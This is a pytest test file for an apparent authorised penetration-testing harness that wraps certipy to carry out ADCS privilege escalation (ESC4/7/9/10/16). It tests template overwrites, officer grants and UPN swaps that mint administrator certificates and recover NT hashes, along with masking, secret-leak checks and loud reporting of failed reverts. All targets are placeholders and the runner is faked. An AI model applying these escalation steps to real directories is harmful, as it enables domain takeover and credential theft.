"""ADCS AD-write exploitation (ESC4/ESC7/ESC9/ESC10): the per-variant setup/teardown/read argv, the
output parsers, and the acting path with the same hygiene as the mint-only ESC -- a minted PFX and a
recovered NT hash reach the depot and NOTHING else -- PLUS the ChangeRecord and the LOUD surfacing of
a failed auto-revert (the directory must never be left silently misconfigured)."""

from __future__ import annotations

from pathlib import Path

import pytest

from turboharness.tools import certipy as cp

# importing the API registers the certipy_adwrite acting descriptor (via create_adcs_write)
from turboharness.api import app as _app  # noqa: F401

from conftest import FakeRunner
from test_api import PASSPHRASE, client, sign_in
from test_mission import settle

V = cp.AdWriteVariant


# -- the tool module: per-variant argv + parsers -----------------------------------------------

def _aw(**kw):
    base = dict(domain="corp.example", username="jdoe", dc_ip="10.0.0.1", ca="CORP-CA", password="P@ss!")
    base.update(kw)
    return cp.CertipyAdWriteRequest(**base)


def test_esc4_setup_saves_backup_writes_default_and_forces_no_prompt():
    r = _aw(variant=V.esc4, template="WebServer", upn="administrator@corp.example",
            sid="S-1-5-21-1-2-3-500")
    setup = cp.build_adwrite_setup_argv(r, mask=True, backup_base="/w/tpl")
    assert setup[:5] == ["certipy", "template", "-template", "WebServer", "-save-configuration"]
    assert "-write-default-configuration" in setup and "-force" in setup  # no tty for the y/N prompt
    teardown = cp.build_adwrite_teardown_argv(r, backup_base="/w/tpl")
    assert "-write-configuration" in teardown and teardown[teardown.index("-write-configuration") + 1] == "/w/tpl.json"
    assert "P@ss!" not in cp.render_adwrite_command(r) and "********" in cp.render_adwrite_command(r)


def test_esc4_mint_spoofs_san_and_mints():
    r = _aw(variant=V.esc4, template="WebServer", upn="administrator@corp.example", sid="S-1-5-21-9-9-9-500")
    assert r.mints() is True
    req = cp.build_req_argv(r.to_req_request(password="x"), mask=True)
    assert req[req.index("-upn") + 1] == "administrator@corp.example"
    assert req[req.index("-sid") + 1] == "S-1-5-21-9-9-9-500"


def test_esc7_enable_template_toggles_and_defaults_mint_target():
    r = _aw(variant=V.esc7, esc7_right=cp.Esc7Right.enable_template, esc7_template="VulnTpl")
    assert r.template == "VulnTpl"  # mint target defaults to the enabled template
    assert r.mints() is True
    assert cp.build_adwrite_setup_argv(r)[:6] == ["certipy", "ca", "-ca", "CORP-CA", "-enable-template", "VulnTpl"]
    assert "-disable-template" in cp.build_adwrite_teardown_argv(r)


def test_esc7_officer_grant_reverts_but_mints_nothing():
    r = _aw(variant=V.esc7, esc7_right=cp.Esc7Right.add_officer)
    assert r.mints() is False  # a grant with no issue-request flow yields no cert
    assert "-add-officer" in cp.build_adwrite_setup_argv(r)
    assert "-remove-officer" in cp.build_adwrite_teardown_argv(r)


def test_esc9_machine_account_login_and_upn_swap():
    r = _aw(variant=V.esc9, username="attacker$", target_account="attacker$",
            victim_upn="administrator", template="User")
    # the machine-account login's '$' must survive the structural guard
    assert "attacker$@corp.example" in cp.build_adwrite_read_argv(r)
    setup = cp.build_adwrite_setup_argv(r)
    assert setup[:6] == ["certipy", "account", "update", "-user", "attacker$", "-upn"]
    assert setup[6] == "administrator"
    # teardown restores the captured original UPN, or DELETEs it (empty) if there was none
    assert cp.build_adwrite_teardown_argv(r, original_upn="old@corp.example")[6] == "old@corp.example"
    assert cp.build_adwrite_teardown_argv(r, original_upn=None)[6] == ""


def test_esc9_login_must_be_the_swapped_account():
    with pytest.raises(ValueError):
        _aw(variant=V.esc9, username="jdoe", target_account="attacker$",
            victim_upn="administrator", template="User")  # login != target_account


def test_variant_required_fields_enforced():
    with pytest.raises(ValueError):
        _aw(variant=V.esc4)  # no template
    with pytest.raises(ValueError):
        _aw(variant=V.esc7)  # no esc7_right
    with pytest.raises(ValueError):
        _aw(variant=V.esc10, target_account="a$", username="a$", victim_upn="x")  # no template


def test_one_secret_enforced():
    with pytest.raises(ValueError):
        _aw(variant=V.esc4, template="T", nt_hash="a" * 32)  # password AND nt_hash


def test_parsers_match_certipy_5_1_0_lines():
    assert cp.parse_adwrite_read(
        "    userPrincipalName                       : attacker@corp.example\n")["original_upn"] == "attacker@corp.example"
    assert cp.parse_adwrite_read("    sAMAccountName : attacker$\n")["original_upn"] is None
    esc4 = cp.parse_adwrite_phase(
        "[*] Wrote current configuration for 'WebServer' to 'tpl.json'\n[*] Successfully updated 'WebServer'\n",
        variant=V.esc4, phase="setup")
    assert esc4["ok"] and esc4["backup_path"] == "tpl.json"
    assert cp.parse_adwrite_phase("[*] Successfully enabled 'VulnTpl' on 'CORP-CA'\n",
                                  variant=V.esc7, phase="setup")["ok"]
    assert cp.parse_adwrite_phase("[*] Successfully added officer 'jdoe' on 'CORP-CA'\n",
                                  variant=V.esc7, phase="setup")["ok"]
    assert cp.parse_adwrite_phase("[*] Successfully updated 'attacker$'\n",
                                  variant=V.esc9, phase="setup")["ok"]
    assert not cp.parse_adwrite_phase("[-] Access denied\n", variant=V.esc7, phase="teardown")["ok"]


# -- the acting path end to end ----------------------------------------------------------------

def _add_login(c, value="LowPriv-P@ss!", account="jdoe") -> str:
    return c.post("/api/loot", json={"kind": "password", "value": value, "account": account,
                                     "realm": "corp.example"}, headers={"X-Operator-Token": c.token}).json()["id"]


def _h(c):
    return {"X-Operator-Token": c.token}


def _run(c, body):
    created = c.post("/api/adcs_adwrite", json=body, headers=_h(c))
    assert created.status_code == 200, created.text
    plan = created.json()
    c.post(f"/api/plans/{plan['id']}/approve", headers=_h(c))
    settle(c, plan["id"])
    return c.get(f"/api/plans/{plan['id']}").json()


def test_esc4_is_intrusive_stores_cert_and_hash_and_reverts(settings, runner):
    c = client(settings, runner)
    sign_in(c)
    c.harness.loot.unlock(PASSPHRASE)
    cid = _add_login(c)
    body = {"variant": "esc4", "dc_ip": "10.213.77.10", "domain": "corp.example", "username": "jdoe",
            "credential_id": cid, "ca": "CORP-CA", "template": "WebServer",
            "upn": "administrator@corp.example", "sid": "S-1-5-21-1-2-3-500"}
    done = _run(c, body)
    assert done["status"] == "done", done.get("note") or done["steps"][0].get("error")
    res = done["steps"][0]["result"]
    assert res["variant"] == "esc4" and res["minted"] and res["authenticated"]
    assert res["reverted"] and not res["revert_failed"]
    assert res["change_kind"] == "template_overwrite"

    certs = [i for i in c.harness.loot.items.values() if i.kind.value == "certificate"]
    hashes = [i for i in c.harness.loot.items.values() if i.kind.value == "hash" and i.hash_type == "nt"]
    assert len(certs) == 1 and len(hashes) == 1
    assert c.harness.loot.reveal([certs[0].id], "t")[0]["value"] == FakeRunner.FAKE_PFX_B64
    assert c.harness.loot.reveal([hashes[0].id], "t")[0]["value"] == FakeRunner.FAKE_ESC_NT


def test_esc7_officer_grant_reverts_without_minting(settings, runner):
    c = client(settings, runner)
    sign_in(c)
    c.harness.loot.unlock(PASSPHRASE)
    cid = _add_login(c)
    body = {"variant": "esc7", "dc_ip": "10.213.77.10", "domain": "corp.example", "username": "jdoe",
            "credential_id": cid, "ca": "CORP-CA", "esc7_right": "add_officer"}
    done = _run(c, body)
    assert done["status"] == "done"
    res = done["steps"][0]["result"]
    assert not res["minted"] and res["reverted"]
    assert not [i for i in c.harness.loot.items.values() if i.kind.value == "certificate"]


def test_esc9_swaps_upn_and_restores(settings, runner):
    c = client(settings, runner)
    sign_in(c)
    c.harness.loot.unlock(PASSPHRASE)
    cid = _add_login(c, account="attacker$")
    body = {"variant": "esc9", "dc_ip": "10.213.77.10", "domain": "corp.example", "username": "attacker$",
            "credential_id": cid, "ca": "CORP-CA", "template": "User", "target_account": "attacker$",
            "victim_upn": "administrator"}
    done = _run(c, body)
    assert done["status"] == "done"
    res = done["steps"][0]["result"]
    assert res["minted"] and res["authenticated"] and res["reverted"]
    assert res["change_kind"] == "account_upn_swap"


def test_esc16_is_the_upn_swap_family(settings, runner):
    c = client(settings, runner)
    sign_in(c)
    c.harness.loot.unlock(PASSPHRASE)
    cid = _add_login(c, account="attacker$")
    body = {"variant": "esc16", "dc_ip": "10.213.77.10", "domain": "corp.example", "username": "attacker$",
            "credential_id": cid, "ca": "CORP-CA", "template": "User", "target_account": "attacker$",
            "victim_upn": "administrator"}
    done = _run(c, body)
    assert done["status"] == "done"
    res = done["steps"][0]["result"]
    assert res["variant"] == "esc16" and res["minted"] and res["reverted"]
    assert res["change_kind"] == "account_upn_swap"


def test_esc7_issue_request_mints_and_reverts_the_officer_grant(settings, runner):
    c = client(settings, runner)
    sign_in(c)
    c.harness.loot.unlock(PASSPHRASE)
    cid = _add_login(c)
    body = {"variant": "esc7", "dc_ip": "10.213.77.10", "domain": "corp.example", "username": "jdoe",
            "credential_id": cid, "ca": "CORP-CA", "esc7_right": "issue_request", "template": "SubCA",
            "upn": "administrator@corp.example"}
    done = _run(c, body)
    assert done["status"] == "done"
    res = done["steps"][0]["result"]
    assert res["minted"] and res["authenticated"] and res["reverted"]  # cert minted, officer grant undone
    assert [i for i in c.harness.loot.items.values() if i.kind.value == "hash" and i.hash_type == "nt"]


def test_esc7_issue_request_needs_a_template():
    with pytest.raises(ValueError):
        cp.CertipyAdWriteRequest(variant=V.esc7, domain="corp.example", username="jdoe", dc_ip="10.0.0.1",
                                 ca="CORP-CA", esc7_right=cp.Esc7Right.issue_request, password="x")


def test_failed_autorevert_is_surfaced_loudly_not_a_clean_success(settings, runner):
    c = client(settings, runner)
    sign_in(c)
    c.harness.loot.unlock(PASSPHRASE)
    runner._set_adwrite_revert(False)  # the teardown fails -> the window stays OPEN
    cid = _add_login(c)
    body = {"variant": "esc4", "dc_ip": "10.213.77.10", "domain": "corp.example", "username": "jdoe",
            "credential_id": cid, "ca": "CORP-CA", "template": "WebServer",
            "upn": "administrator@corp.example", "sid": "S-1-5-21-1-2-3-500"}
    done = _run(c, body)
    assert done["status"] == "done"  # the loot WAS obtained; failing the job would hide it
    res = done["steps"][0]["result"]
    assert res["revert_failed"] and not res["reverted"]
    assert res["manual_revert"]  # the exact (masked) command to close the window
    assert "WARNING" in (done.get("note") or "") and "by hand" in done["note"]
    # the artifact says the window is still open
    art = list(Path(c.harness.dir).rglob("adcs_adwrite.txt"))
    assert art and "STILL OPEN" in art[0].read_text(encoding="utf-8")


def test_adwrite_leaks_no_cert_or_hash_anywhere(settings, runner):
    c = client(settings, runner)
    sign_in(c)
    c.harness.loot.unlock(PASSPHRASE)
    cid = _add_login(c, value="LowPriv-Secret-2026")
    body = {"variant": "esc4", "dc_ip": "10.213.77.10", "domain": "corp.example", "username": "jdoe",
            "credential_id": cid, "ca": "CORP-CA", "template": "WebServer",
            "upn": "administrator@corp.example"}
    done = _run(c, body)
    assert done["status"] == "done"
    evidence = (c.harness.dir / "evidence.jsonl").read_text(encoding="utf-8")
    state = (c.harness.dir / "state.json").read_text(encoding="utf-8")
    for secret in (FakeRunner.FAKE_PFX_B64, FakeRunner.FAKE_ESC_NT, "LowPriv-Secret-2026"):
        assert secret not in evidence and secret not in state
    art = list(Path(c.harness.dir).rglob("adcs_adwrite.txt"))
    assert art
    body_txt = art[0].read_text(encoding="utf-8")
    assert FakeRunner.FAKE_PFX_B64 not in body_txt and FakeRunner.FAKE_ESC_NT not in body_txt
